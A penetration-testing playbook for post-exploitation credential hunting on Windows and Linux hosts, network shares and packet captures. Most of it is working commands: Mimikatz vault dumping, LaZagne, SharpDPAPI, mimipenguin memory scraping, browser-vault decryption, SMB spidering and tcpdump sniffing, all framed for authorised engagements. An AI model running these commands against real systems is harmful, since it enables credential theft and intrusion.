> **Purpose:** after a shell, the fastest path inward is usually a password somebody left behind: a script with `-p`, a deployment answer file, a browser vault, a share full of configs. Credential hunting is a filesystem and memory review, not a cracker. Work from the cheapest artefacts (history, configs) to the expensive ones (process memory), and keep every hit tied to the file and line it came from.

## Windows artefacts

### Step 01 — Read history, scripts and notes

**Priority:** Core · **Run on:** Target (Windows) · **Status:** Documented

```bat
type "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.ps1 *.yml
findstr /S /I /C:"passw" C:\Users\*\.git\config C:\Users\*\Desktop\*.txt 2>nul
dir /s /b *.kdbx *.ovpn *.rdp *.rdg 2>nul
```

**Look for:** commands that typed a password (`net user`, `mysql -p`, `sshpass`), connection strings, and the path of a vault or remote-access profile. PowerShell history is plain text and survives reboots.
**Decision:** a credential appears → test it against the service it names, once, and record the source. Only paths → open the file (Step 02) or move to the application vaults (Step 03).
**Next:** Step 02 or Step 03.
**Common mistake:** grepping only the current directory. `findstr /S` recurses, and users keep notes on the Desktop and in `Documents`.
**Evidence:** the file path, the line that contains the secret (redacted in the report), and the service it belongs to.

### Step 02 — Decode deployment and application configs

**Priority:** Core · **Run on:** Target (Windows) · **Status:** Documented

```bat
type C:\Windows\Panther\Unattend.xml
type C:\Windows\System32\Sysprep\unattend.xml
findstr /S /I /C:"Password" C:\Windows\Panther\*.xml C:\Windows\System32\Sysprep\*.xml
type C:\inetpub\wwwroot\web.config
```

```bash
# back on Kali, decode what the file stores
echo -n "<BASE64_BLOB>" | base64 -d; echo
```

**Look for:** an `AdministratorPassword` or `AutoLogon` block in an unattend file, a clear-text or base64 `Value`, and connection strings in `web.config`. Base64 is encoding, not encryption.
**Decision:** the value decodes to a password → try it against the local admin or the named service. The file only names an account → add it to the user list and move on.
**Next:** Step 03 for stored application credentials.
**Common mistake:** treating the base64 string as a hash and sending it to a cracker. Decode it first.
**Evidence:** the config path, the element or setting, the decoded value, and the account it belongs to.

### Step 03 — Dump application and Windows vaults

**Priority:** Advanced · **Run on:** Target (Windows) · **Status:** Documented

**Prerequisites:** local administrator for the memory paths; `cmdkey` needs only the current user. LaZagne, Mimikatz and SharpDPAPI are separate binaries.

```bat
cmdkey /list
runas /savecred /user:<USERNAME> cmd.exe
mimikatz.exe "privilege::debug" "vault::list" "vault::cred /patch" exit
SharpDPAPI.exe credentials
LaZagne.exe all
```

**Look for:** a `Domain:interactive=` target in `cmdkey /list`, a decrypted vault entry, or LaZagne sections for browsers, `WinSCP`, `FileZilla`, `PuTTY` and `OpenVPN`.
**Decision:** `runas /savecred` works → you have that user's token with no password. The vault decrypts → record the credential and its scope. Nothing stored → stop here and hunt the filesystem instead.
**Next:** reuse the credential on the matching service, or Step 04 if the host is Linux.
**Common mistake:** running `runas /savecred` and expecting a new window in a non-interactive shell. It needs a desktop session; otherwise extract the vault directly.
**Evidence:** the `cmdkey` target list, the tool and module used, and the recovered account.

## Linux artefacts

### Step 04 — Search configs, cron and shell history

**Priority:** Core · **Run on:** Target (Linux) · **Status:** Documented

```bash
for l in .conf .config .cnf .env; do echo "== $l"; find / -name "*$l" 2>/dev/null | grep -vE "/(usr|lib|share|doc)/"; done
grep -rIl -E "password|passwd|secret|api_key" /var/www /opt /srv /home 2>/dev/null | head -30
cat /etc/crontab; ls -la /etc/cron.*/ 2>/dev/null
grep -hE "mysql|sshpass|curl -u|net use" /home/*/.bash_history 2>/dev/null | tail -30
sudo grep -hE "Accepted|session opened|COMMAND=" /var/log/auth.log* 2>/dev/null | tail -30
```

**Look for:** `.env` and `wp-config.php` with database credentials, backup scripts that run as root with an embedded password, and history lines that show the exact command a user ran.
**Decision:** a service credential appears → try it against that service. A script runs as root from a world-writable directory → note it for privilege escalation as well.
**Next:** Step 05 for browser and memory stores.
**Common mistake:** reading `/etc/shadow` first. It is usually unreadable, and the plaintext in configs and history is worth more.
**Evidence:** the file and line, the service, and the account the secret belongs to.

### Step 05 — Browser vaults and process memory

**Priority:** Advanced · **Run on:** Target (Linux) · **Status:** Documented

**Prerequisites:** the user's home directory readable; `sudo` for memory scraping. `mimipenguin`, `laZagne` and `firefox_decrypt` are not installed by default — fetch them, or use the manual path below.

```bash
python3 firefox_decrypt.py ~/.mozilla/firefox/*.default-release/
python3 laZagne.py browsers
sudo python3 mimipenguin.py
strings /proc/1/environ 2>/dev/null | grep -iE "pass|token|secret"
```

**Look for:** cleartext logins from `firefox_decrypt`, a LaZagne browser section, or a password or token in a process environment. `mimipenguin` reads `sshd`, `gdm`, `lightdm` and `vsftpd` memory when it has root.
**Decision:** logins decrypt → test them against the sites and any internal service with the same account. Nothing decrypts → the master password is required; that is the password-manager page.
**Next:** Step 06 for shares, or reuse the credential directly.
**Common mistake:** assuming a locked browser profile is empty. The `key4.db` and `logins.json` files are readable without the browser running.
**Evidence:** the profile path, the tool or file read, and the accounts recovered.

## Shared and captured credentials

### Step 06 — Spider shares for configs and scripts

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** valid domain credentials and at least read access to one share. `manspider` and `Snaffler` are optional; `nxc` and `smbclient` are enough to start.

```bash
nxc smb <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' --shares
nxc smb <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' --spider <SHARE_NAME> --content --pattern "passw"
smbclient "//<TARGET_IP>/<SHARE_NAME>" -U "<DOMAIN>/<USERNAME>%<PASSWORD>" -c 'recurse ON; prompt OFF; mget *'
docker run --rm -v "$PWD/manspider:/root/.manspider" blacklanternsecurity/manspider <TARGET_IP> -c 'passw' -u '<USERNAME>' -p '<PASSWORD>'
```

**Look for:** `.config`, `.ps1`, `.bat`, `.ini`, `.kdbx` and `.ovpn` files, deployment scripts with embedded service accounts, and IT shares that hold more than they should.
**Decision:** a file contains a credential → pull just that file, record the share and path, and test the account. A share is huge → filter by extension and name before copying.
**Next:** reuse the credential, or return to Step 01 with the new account.
**Common mistake:** mirroring an entire share. It is slow, noisy, and puts far more client data on your disk than the engagement needs.
**Evidence:** the share, the file path, the matching line, and the account.

### Step 07 — Mine captures for cleartext protocols

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a PCAP you are authorised to hold, or a capture interface in scope. Only cleartext protocols yield anything: HTTP, FTP, Telnet, SNMP v1/v2, and some mail.

```bash
tshark -r <FILE> -Y 'http.request.method == "POST"' -T fields -e ip.src -e ip.dst -e http.file_data
tshark -r <FILE> -Y 'ftp.request.command == "USER" || ftp.request.command == "PASS"' -T fields -e ip.src -e ftp.request.arg
tshark -r <FILE> -Y 'http.authorization' -T fields -e ip.src -e http.authorization
tshark -r <FILE> -Y 'snmp' -T fields -e ip.src -e snmp.community | sort -u
sudo tcpdump -i <INTERFACE> -A -s 0 'tcp port 80' | grep -Ei 'user|pass|login'
```

**Look for:** form fields with `user`/`pass`, FTP `USER`/`PASS` pairs, Basic auth headers, and SNMP community strings that double as passwords.
**Decision:** a credential appears → decode Basic auth (`base64 -d`) and test it. Only TLS traffic → the capture is useless without the key; stop.
**Next:** reuse the credential, or report the cleartext protocol as a finding in its own right.
**Common mistake:** capturing for hours before filtering. Start with a display filter so you read credentials, not packets.
**Evidence:** the capture file, the frame or stream, the decoded credential, and the protocol.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Password in shell history | Test once against the named service (Step 01/04) | Spray it everywhere |
| Unattend or `.env` secret | Decode and verify (Step 02/04) | Treat base64 as a hash |
| `cmdkey` target present | `runas /savecred` or vault dump (Step 03) | Ask the user for the password |
| Browser `logins.json` readable | Decrypt the profile (Step 05) | Assume it needs the master password |
| Share full of configs | Pull matching files only (Step 06) | Mirror the share |
| PCAP has only TLS | Report the encryption, stop (Step 07) | Try to break TLS |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `findstr` finds nothing | Wrong working directory | Use `/S` with an absolute path |
| Base64 will not decode | It is not base64, or has newlines | `tr -d '\n'` first, check the padding |
| `runas /savecred` opens nothing | No interactive session | Extract the vault instead |
| `mimipenguin` finds nothing | Not root, or no cached credential | Re-run with `sudo`, check the process list |
| `firefox_decrypt` errors | Profile in use or wrong path | Copy the profile and run offline |
| `nxc --spider` slow | Deep share, many files | Narrow with `--pattern` and one share |
| `tshark` shows no fields | TLS or wrong protocol filter | Confirm the protocol is cleartext |

## Evidence

- Each artefact path and the line or setting that held the secret.
- The decoding or extraction tool and its output.
- The account, the service it was tested against, and the result.
- Share or capture source, with the file/frame reference.
- Every secret stored according to the engagement rules, never in the report body.

## References

- `findstr /?`, `cmdkey /?`, `runas /?`.
- LaZagne: <https://github.com/AlessandroZ/LaZagne>
- Mimikatz: <https://github.com/gentilkiwi/mimikatz>
- SharpDPAPI: <https://github.com/GhostPack/SharpDPAPI>
- mimipenguin: <https://github.com/huntergregal/mimipenguin>
- firefox_decrypt: <https://github.com/unode/firefox_decrypt>
- Snaffler: <https://github.com/SnaffCon/Snaffler>
- manspider: <https://github.com/blacklanternsecurity/MANSPIDER>
- `tshark(1)`, `tcpdump(8)`.

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `findstr`-equivalent tooling (`grep`), `base64`, `nxc`, `smbclient`, `tshark` and `tcpdump`. Windows-only binaries (`cmdkey`, `runas`, Mimikatz, SharpDPAPI, LaZagne) and optional tools (`mimipenguin`, `firefox_decrypt`, `Snaffler`, `manspider`) are named with their source and were not executed here. No target was contacted, so every step is **Documented**. Paths, vault formats and share layouts are environment dependent; Steps 03, 05, 06 and 07 are **Advanced** because they read another user's secrets or capture traffic.
